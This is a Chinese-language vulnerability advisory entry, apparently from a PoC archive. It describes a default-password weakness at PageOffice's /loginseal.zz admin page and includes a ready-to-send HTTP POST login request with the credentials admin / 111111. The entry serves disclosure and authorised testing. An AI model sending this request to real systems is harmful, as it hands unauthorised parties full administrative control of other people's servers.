---
title: PageOffice /loginseal.zz 默认口令漏洞
cve: ''
severity: 高危
type: 默认口令
vendor: ''
product: PageOffice
published: '2025-09-19'
poc: Public
language: http
source: https://gobysec.net/updates#PageOffice
biupoc_url: https://poc.biu.life/ti/ndIPYk75EbRYdkPXRkOhTWGLphgFbml7HLqn61mDDtVU1tll3YnoiTxb5VDpUnAzJOLFoc7dAZbE7mlM9MiQjnEwgPDTtw
references:
- https://github.com/zhuozhengsoft/jsp-pageoffice
- https://www.pageoffice.cn/pages/ca16d4/
- https://www.cnblogs.com/sunBinary/p/11112214.html
- https://github.com/zhuozhengsoft/springmvc-pageoffice
- https://www.cnblogs.com/liuys635/p/12692749.html
- https://gitee.com/pageoffice/PageOffice6-Net-Core
---

# PageOffice /loginseal.zz 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ndIPYk75EbRYdkPXRkOhTWGLphgFbml7HLqn61mDDtVU1tll3YnoiTxb5VDpUnAzJOLFoc7dAZbE7mlM9MiQjnEwgPDTtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：默认口令
- **影响产品**：PageOffice
- **收录日期**：2025-09-19
- **PoC 状态**：Public

## 描述

PAGEOFFICE是由卓正软件自主开发的互联网私有云OFFICE技术解决方案。北京卓正志远软件有限公司PageOffice的 /loginseal.zz 存在弱口令漏洞，攻击者可以利用这一弱点，直接访问该URL，并使用这些广为人知的默认凭证尝试登录。一旦登录成功，攻击者将获得该后台的完整管理权限。

## PoC

```http
POST /loginseal.zz HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 38
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15

TextUserName=admin&TextPassword=111111
```

独立文件：[`pocs/2025/2025_pageoffice-loginseal-zz-默认口令漏洞.http`](../../pocs/2025/2025_pageoffice-loginseal-zz-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#PageOffice
- https://github.com/zhuozhengsoft/jsp-pageoffice
- https://www.pageoffice.cn/pages/ca16d4/
- https://www.cnblogs.com/sunBinary/p/11112214.html
- https://github.com/zhuozhengsoft/springmvc-pageoffice
- https://www.cnblogs.com/liuys635/p/12692749.html
- https://gitee.com/pageoffice/PageOffice6-Net-Core
